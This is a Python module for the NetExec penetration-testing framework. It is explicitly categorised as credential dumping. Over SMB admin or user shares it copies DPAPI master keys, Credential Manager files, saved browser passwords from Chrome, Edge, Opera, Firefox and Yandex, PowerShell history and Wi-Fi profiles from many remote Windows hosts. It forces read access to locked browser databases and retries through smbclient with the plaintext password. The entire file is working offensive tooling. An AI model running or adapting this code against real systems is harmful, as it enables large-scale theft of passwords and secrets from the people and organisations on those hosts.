#!/usr/bin/env python3
# ~/.nxc/modules/dpapi_collector.py

import os
import subprocess
from nxc.paths import NXC_PATH
from nxc.helpers.misc import CATEGORY

# Browsers keep SQLite databases (Login Data, key4.db, ...) open for writing.
# FILE_SHARE_READ alone makes SMB CREATE fail with STATUS_SHARING_VIOLATION on
# such files; allow read/write/delete so the file can be read while it is open.
SHARE_READ_WRITE_DELETE = 0x1 | 0x2 | 0x4

# SQLite may keep recently written rows in sidecar files. Copy them together
# with the main database so offline decryption sees the complete dataset.
SQLITE_SIDECARS = ('-wal', '-shm', '-journal')


class NXCModule:
    name = "dpapi_collector"
    description = "Collect DPAPI (CredMan), browser, PowerShell history and Wi-Fi profiles (Windows-like layout)"
    supported_protocols = ["smb"]
    opsec_safe = True
    multiple_hosts = True
    category = CATEGORY.CREDENTIAL_DUMPING

    def options(self, context, module_options):
        self.out_dir = module_options.get("OUT", os.path.join(NXC_PATH, "collected"))
        os.makedirs(self.out_dir, exist_ok=True)
        self.context = context

        self.collect_credman = module_options.get("CREDMAN", "true").lower() in ("1", "true", "yes")
        self.collect_browsers = module_options.get("BROWSERS", "true").lower() in ("1", "true", "yes")
        self.collect_powershell = module_options.get("POWERSHELL", "true").lower() in ("1", "true", "yes")
        self.collect_wifi = module_options.get("WIFI", "true").lower() in ("1", "true", "yes")

        if not any([self.collect_credman, self.collect_browsers,
                    self.collect_powershell, self.collect_wifi]):
            self.collect_enabled = False
            context.log.fail("All collection options are false — nothing to collect.")
            return
        self.collect_enabled = True

        context.log.debug(
            f"Loot dir: {self.out_dir}, credman={self.collect_credman}, "
            f"browsers={self.collect_browsers}, powershell={self.collect_powershell}, "
            f"wifi={self.collect_wifi}"
        )

    def on_admin_login(self, context, connection):
        self.host = connection.host
        self.username = connection.username
        self.password = connection.password
        self.domain = connection.domain
        self._collect(context, connection, admin=True)

    def on_login(self, context, connection):
        if connection.admin_privs:
            return
        self.host = connection.host
        self.username = connection.username
        self.password = connection.password
        self.domain = connection.domain
        context.log.info(f"[*] No admin privileges. Fallback collection from {connection.host}...")
        self._collect(context, connection, admin=False)

    def _collect(self, context, connection, admin=True):
        host = connection.host
        smb = connection.conn
        if not smb:
            context.log.fail("No SMB connection.")
            return
        if not getattr(self, 'collect_enabled', True):
            return

        # Keep per-host credentials local: the module instance is shared when
        # multiple_hosts is enabled, so self.host/self.password are not safe.
        auth = (host, connection.username, connection.password, connection.domain)

        try:
            shares = [s['shi1_netname'][:-1] for s in smb.listShares()]
        except Exception as e:
            context.log.fail(f"Failed to list shares: {e}")
            return

        candidate_shares = []
        if admin:
            if 'C$' in shares:
                candidate_shares.append('C$')
            elif 'ADMIN$' in shares:
                candidate_shares.append('ADMIN$')
        else:
            if 'Users' in shares:
                candidate_shares.append('Users')
            if 'C$' in shares:
                candidate_shares.append('C$')

        if not candidate_shares:
            context.log.fail("No accessible shares.")
            return

        found_any = False
        for share_name in candidate_shares:
            context.log.info(f"[*] Trying share: {share_name}")

            if share_name == 'Users':
                users_root = '*'
                user_prefix = ''
            else:
                users_root = 'Users\\*'
                user_prefix = 'Users\\'

            # C$ is rooted at the drive; standard ADMIN$ is rooted at %SystemRoot%.
            # Keep the existing local output layout for downstream compatibility.
            if share_name in ('C$', 'ADMIN$'):
                base_local = os.path.join(self.out_dir, host)
                os.makedirs(base_local, exist_ok=True)
                if share_name == 'ADMIN$':
                    system_protect_remote = 'System32\\Microsoft\\Protect\\S-1-5-18'
                else:
                    system_protect_remote = 'Windows\\System32\\Microsoft\\Protect\\S-1-5-18'
                system_protect_local = os.path.join(base_local, 'Windows', 'System32', 'Microsoft', 'Protect', 'S-1-5-18')
                cnt = self.download_dir(smb, share_name, system_protect_remote,
                                        system_protect_local, auth=auth)
                if cnt > 0:
                    found_any = True

                # ProgramData is outside the standard ADMIN$ share root.
                if self.collect_wifi and share_name == 'C$':
                    wifi_remote = 'ProgramData\\Microsoft\\Wlansvc\\Profiles\\Interfaces'
                    wifi_local = os.path.join(base_local, 'ProgramData', 'Microsoft', 'Wlansvc', 'Profiles', 'Interfaces')
                    if self.download_dir(smb, share_name, wifi_remote, wifi_local, auth=auth) > 0:
                        found_any = True

            if share_name == 'ADMIN$':
                context.log.info(
                    '[*] ADMIN$ is rooted at %SystemRoot%: user profiles and '
                    'ProgramData/Wi-Fi collection are skipped through this share. '
                    'Use an accessible drive-root share for those paths.'
                )
                continue

            try:
                users = smb.listPath(share_name, users_root)
            except Exception as e:
                context.log.debug(f"Failed to list {users_root} on {share_name}: {e}")
                continue

            for user in users:
                name = user.get_longname()
                if not user.is_directory() or name in ['.', '..', 'Public', 'Default', 'Default User', 'All Users']:
                    continue

                context.log.info(f"  [*] User: {name}")
                base_local = os.path.join(self.out_dir, host)
                os.makedirs(base_local, exist_ok=True)
                remote_home = f'{user_prefix}{name}'
                user_local = os.path.join(base_local, 'Users', name)

                # --- DPAPI / Credential Manager ---
                if self.collect_credman:
                    if self.download_dir(smb, share_name, f'{remote_home}\\AppData\\Roaming\\Microsoft\\Credentials',
                                         os.path.join(user_local, 'AppData', 'Roaming', 'Microsoft', 'Credentials'), auth=auth) > 0:
                        found_any = True
                    if self.download_dir(smb, share_name, f'{remote_home}\\AppData\\Local\\Microsoft\\Credentials',
                                         os.path.join(user_local, 'AppData', 'Local', 'Microsoft', 'Credentials'), auth=auth) > 0:
                        found_any = True

                    protect_base = f'{remote_home}\\AppData\\Roaming\\Microsoft\\Protect'
                    try:
                        protect_items = smb.listPath(share_name, protect_base + '\\*')
                        for item in protect_items:
                            if not item.is_directory() or item.get_longname() in ['.', '..']:
                                continue
                            sid = item.get_longname()
                            if self.download_dir(smb, share_name, f'{protect_base}\\{sid}',
                                                 os.path.join(user_local, 'AppData', 'Roaming', 'Microsoft', 'Protect', sid), auth=auth) > 0:
                                found_any = True
                    except Exception:
                        pass

                # --- Browsers ---
                if self.collect_browsers:
                    # Firefox
                    ff_profiles = f'{remote_home}\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles'
                    try:
                        profiles = smb.listPath(share_name, ff_profiles + '\\*')
                        for prof in profiles:
                            if not prof.is_directory() or prof.get_longname() in ['.', '..']:
                                continue
                            pname = prof.get_longname()
                            for fname in ['logins.json', 'key4.db', 'key3.db', 'signons.sqlite', 'prefs.js']:
                                remote_file = f'{ff_profiles}\\{pname}\\{fname}'
                                local_file = os.path.join(user_local, 'AppData', 'Roaming', 'Mozilla',
                                                          'Firefox', 'Profiles', pname, fname)
                                if self.download_file(smb, share_name, remote_file, local_file, auth=auth):
                                    found_any = True
                                    if fname in ('key4.db', 'key3.db', 'signons.sqlite'):
                                        self.download_sqlite_sidecars(
                                            smb, share_name, remote_file, local_file, auth=auth
                                        )
                    except Exception:
                        pass

                    # Chromium browsers: Local State once per browser,
                    # Login Data for every profile (Default + Profile N).
                    if self.collect_chromium(smb, share_name, remote_home, user_local, auth=auth):
                        found_any = True

                    # Yandex
                    yandex_base = f'{remote_home}\\AppData\\Local\\Yandex\\YandexBrowser\\User Data'
                    if self.download_file(smb, share_name, f'{yandex_base}\\Local State',
                                          os.path.join(user_local, 'AppData', 'Local', 'Yandex', 'YandexBrowser', 'User Data', 'Local State'), auth=auth):
                        found_any = True
                    try:
                        profiles = smb.listPath(share_name, yandex_base + '\\*')
                        for prof in profiles:
                            if not prof.is_directory() or prof.get_longname() in ['.', '..']:
                                continue
                            pname = prof.get_longname()
                            if not (pname == 'Default' or pname.startswith('Profile ')):
                                continue
                            remote_file = f'{yandex_base}\\{pname}\\Ya Passman Data'
                            local_file = os.path.join(user_local, 'AppData', 'Local', 'Yandex',
                                                      'YandexBrowser', 'User Data', pname, 'Ya Passman Data')
                            if self.download_file(smb, share_name, remote_file, local_file, auth=auth):
                                found_any = True
                                self.download_sqlite_sidecars(
                                    smb, share_name, remote_file, local_file, auth=auth
                                )
                    except Exception:
                        pass

                # --- PowerShell history ---
                if self.collect_powershell:
                    ps_history = f'{remote_home}\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadline\\ConsoleHost_history.txt'
                    if self.download_file(smb, share_name, ps_history,
                                          os.path.join(user_local, 'AppData', 'Roaming', 'Microsoft',
                                                       'Windows', 'PowerShell', 'PSReadline',
                                                       'ConsoleHost_history.txt'), auth=auth):
                        found_any = True

        if not found_any:
            context.log.fail("[-] Nothing collected.")
        else:
            context.log.highlight(f"Collection from {host} finished.")

    @staticmethod
    def _is_chromium_profile(name):
        return name == 'Default' or name.startswith('Profile ')

    def collect_chromium(self, smb, share, remote_home, user_local, auth=None):
        """Download Local State + Login Data for every Chromium profile.

        Chrome/Edge keep profiles in Default/ and Profile N/; Opera may also
        keep a Login Data file directly in the browser root.
        """
        browsers = [
            ('AppData', 'Local', 'Google', 'Chrome', 'User Data'),
            ('AppData', 'Local', 'Microsoft', 'Edge', 'User Data'),
            ('AppData', 'Roaming', 'Opera Software', 'Opera Stable'),
            ('AppData', 'Roaming', 'Opera Software', 'Opera GX Stable'),
        ]
        found = False
        for remote_parts in browsers:
            remote_base = remote_home + '\\' + '\\'.join(remote_parts)
            local_base = os.path.join(user_local, *remote_parts)

            if self.download_file(smb, share, f'{remote_base}\\Local State',
                                  os.path.join(local_base, 'Local State'), auth=auth):
                found = True

            if 'Opera Software' in remote_parts:
                root_remote = f'{remote_base}\\Login Data'
                root_local = os.path.join(local_base, 'Login Data')
                if self.download_file(smb, share, root_remote, root_local, auth=auth):
                    found = True
                    self.download_sqlite_sidecars(smb, share, root_remote, root_local, auth=auth)

            try:
                entries = smb.listPath(share, remote_base + '\\*')
            except Exception as e:
                self.context.log.debug(f'[chromium] cannot list {remote_base}: {e}')
                continue

            for entry in entries:
                if not entry.is_directory():
                    continue
                pname = entry.get_longname() or ''
                if pname in ('.', '..') or not self._is_chromium_profile(pname):
                    continue
                login_remote = f'{remote_base}\\{pname}\\Login Data'
                login_local = os.path.join(local_base, pname, 'Login Data')
                if self.download_file(smb, share, login_remote, login_local, auth=auth):
                    found = True
                    self.download_sqlite_sidecars(smb, share, login_remote, login_local, auth=auth)
        return found

    def download_file(self, smb, share, remote_path, local_path, auth=None):
        try:
            os.makedirs(os.path.dirname(local_path), exist_ok=True)
            self.context.log.debug(f"[download_file] {share}:{remote_path} -> {local_path}")
            try:
                with open(local_path, 'wb') as fh:
                    smb.getFile(share, remote_path, fh.write,
                                shareAccessMode=SHARE_READ_WRITE_DELETE)
                if os.path.getsize(local_path) > 0:
                    self.context.log.debug(f"[download_file] OK via getFile: {remote_path}")
                    return True
            except Exception as e:
                err_str = str(e)
                self.context.log.debug(f"[download_file] getFile failed: {e}")
                if "STATUS_OBJECT_PATH_NOT_FOUND" in err_str or "STATUS_OBJECT_NAME_NOT_FOUND" in err_str:
                    self.context.log.debug(f"[download_file] File does not exist, skip: {remote_path}")
                    if os.path.exists(local_path):
                        os.remove(local_path)
                    return False
                if "STATUS_SHARING_VIOLATION" in err_str or "STATUS_LOCK_NOT_GRANTED" in err_str:
                    self.context.log.info(
                        f"[download_file] locked (browser running?), trying smbclient: {remote_path}"
                    )
            fallback = auth
            if not fallback:
                fallback = (
                    getattr(self, 'host', ''),
                    getattr(self, 'username', ''),
                    getattr(self, 'password', ''),
                    getattr(self, 'domain', '') or '',
                )
            host, username, password, domain = fallback
            if host and username and password:
                domain = domain or ''
                auth_value = f"{domain}/{username}%{password}" if domain else f"{username}%{password}"
                cmd = ['smbclient', f'//{host}/{share}', '-U', auth_value,
                       '-c', f'get "{remote_path}" "{local_path}"']
                self.context.log.debug(f"[download_file] smbclient: {' '.join(cmd)}")
                try:
                    result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                    if os.path.exists(local_path) and os.path.getsize(local_path) > 0:
                        self.context.log.debug(f"[download_file] OK via smbclient: {remote_path} ({os.path.getsize(local_path)} bytes)")
                        return True
                    else:
                        self.context.log.debug(f"[download_file] smbclient did not fetch: {result.stderr[:200] if result.stderr else 'file not found'}")
                except Exception as e:
                    self.context.log.debug(f"[download_file] smbclient error: {e}")
            else:
                self.context.log.debug(
                    "[download_file] smbclient fallback skipped: no plaintext password"
                )
            if os.path.exists(local_path):
                os.remove(local_path)
            return False
        except Exception as e:
            self.context.log.debug(f"[download_file] Error for {remote_path}: {e}")
            if os.path.exists(local_path):
                os.remove(local_path)
            return False

    def download_dir(self, smb, share, remote_path, local_path, auth=None):
        count = 0
        try:
            files = smb.listPath(share, remote_path + '\\*')
        except Exception as e:
            self.context.log.debug(f"[download_dir] cannot list {share}:{remote_path}: {e}")
            return count
        for f in files:
            name = f.get_longname() or ''
            if not name or name in ('.', '..'):
                continue
            remote_file = remote_path + '\\' + name
            local_file = os.path.join(local_path, name)
            if f.is_directory():
                os.makedirs(local_file, exist_ok=True)
                count += self.download_dir(smb, share, remote_file, local_file, auth=auth)
            elif self.download_file(smb, share, remote_file, local_file, auth=auth):
                count += 1
        return count

    def download_sqlite_sidecars(self, smb, share, remote_path, local_path, auth=None):
        for suffix in SQLITE_SIDECARS:
            self.download_file(smb, share, remote_path + suffix, local_path + suffix, auth=auth)
